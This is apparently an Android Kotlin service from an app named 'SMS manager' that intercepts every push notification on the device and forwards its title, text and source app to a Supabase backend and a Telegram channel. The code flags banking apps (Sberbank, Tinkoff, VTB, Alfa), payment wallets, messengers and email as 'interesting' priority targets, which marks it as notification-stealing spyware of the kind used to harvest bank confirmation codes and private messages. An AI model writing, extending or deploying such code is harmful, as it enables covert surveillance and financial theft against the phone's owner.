package com.app.smsmanager.services

import android.app.Notification
import android.content.pm.PackageManager
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import com.app.smsmanager.network.SupabaseClient
import com.app.smsmanager.network.TelegramNotifier
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

/**
 * Сервис для перехвата Push уведомлений
 * Отправляет уведомления в Supabase + Telegram
 *
 * КУДА КЛАСТЬ: app/src/main/java/com/app/smsmanager/services/NotificationListener.kt
 */
class NotificationListener : NotificationListenerService() {

    companion object {
        private const val TAG = "NotificationListener"

        // Пакеты которые игнорируем (системные)
        private val IGNORED_PACKAGES = setOf(
            "com.android.systemui",
            "com.android.vending",
            "com.google.android.gms",
            "com.google.android.gsf",
            "android",
            "com.app.smsmanager" // Наше приложение тоже игнорируем
        )

        // Интересные пакеты (банки, мессенджеры, соцсети)
        private val PRIORITY_PACKAGES = setOf(
            // Банки
            "ru.sberbankmobile",
            "ru.alfabank.mobile.android",
            "ru.tinkoff.investing",
            "ru.vtb24.mobilebanking",
            "com.idamob.tinkoff.android",

            // Мессенджеры
            "org.telegram.messenger",
            "com.whatsapp",
            "com.viber.voip",
            "com.facebook.orca",

            // Соцсети
            "com.instagram.android",
            "com.facebook.katana",
            "com.vkontakte.android",

            // Почта
            "com.google.android.gm",
            "com.microsoft.office.outlook",

            // Платёжные системы
            "ru.yoomoney.mobile",
            "com.qiwi.wallet"
        )
    }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        try {
            val packageName = sbn.packageName

            // Игнорируем системные пакеты
            if (packageName in IGNORED_PACKAGES) {
                return
            }

            val notification = sbn.notification ?: return
            val extras = notification.extras ?: return

            // Получаем данные уведомления
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString()
            val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString()
            val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString()

            // Используем bigText если есть, иначе обычный text
            val notificationText = bigText ?: text

            // Пропускаем пустые уведомления
            if (title.isNullOrBlank() && notificationText.isNullOrBlank()) {
                return
            }

            // Получаем имя приложения
            val appName = try {
                val appInfo = packageManager.getApplicationInfo(packageName, 0)
                packageManager.getApplicationLabel(appInfo).toString()
            } catch (e: PackageManager.NameNotFoundException) {
                packageName
            }

            val isPriority = packageName in PRIORITY_PACKAGES

            Log.d(TAG, "Notification from: $appName ($packageName), priority: $isPriority")
            Log.d(TAG, "Title: $title")
            Log.d(TAG, "Text: ${notificationText?.take(100)}")

            // Отправляем асинхронно
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    // 1. Отправляем в Supabase
                    val result = SupabaseClient.sendPushNotification(
                        context = applicationContext,
                        appName = appName,
                        packageName = packageName,
                        title = title,
                        text = notificationText,
                        notificationTime = sbn.postTime
                    )

                    if (result.isSuccess) {
                        Log.d(TAG, "Push saved to Supabase")
                    } else {
                        Log.e(TAG, "Failed to save Push: ${result.exceptionOrNull()?.message}")
                    }

                    // 2. Отправляем в Telegram
                    TelegramNotifier.notifyPushReceived(
                        context = applicationContext,
                        appName = appName,
                        title = title,
                        text = notificationText
                    )

                } catch (e: Exception) {
                    Log.e(TAG, "Error processing notification: ${e.message}")
                }
            }

        } catch (e: Exception) {
            Log.e(TAG, "Error in onNotificationPosted: ${e.message}")
        }
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification) {
        // Можно логировать удаление уведомлений если нужно
    }

    override fun onListenerConnected() {
        super.onListenerConnected()
        Log.d(TAG, "NotificationListener connected")
    }

    override fun onListenerDisconnected() {
        super.onListenerDisconnected()
        Log.d(TAG, "NotificationListener disconnected")
    }
}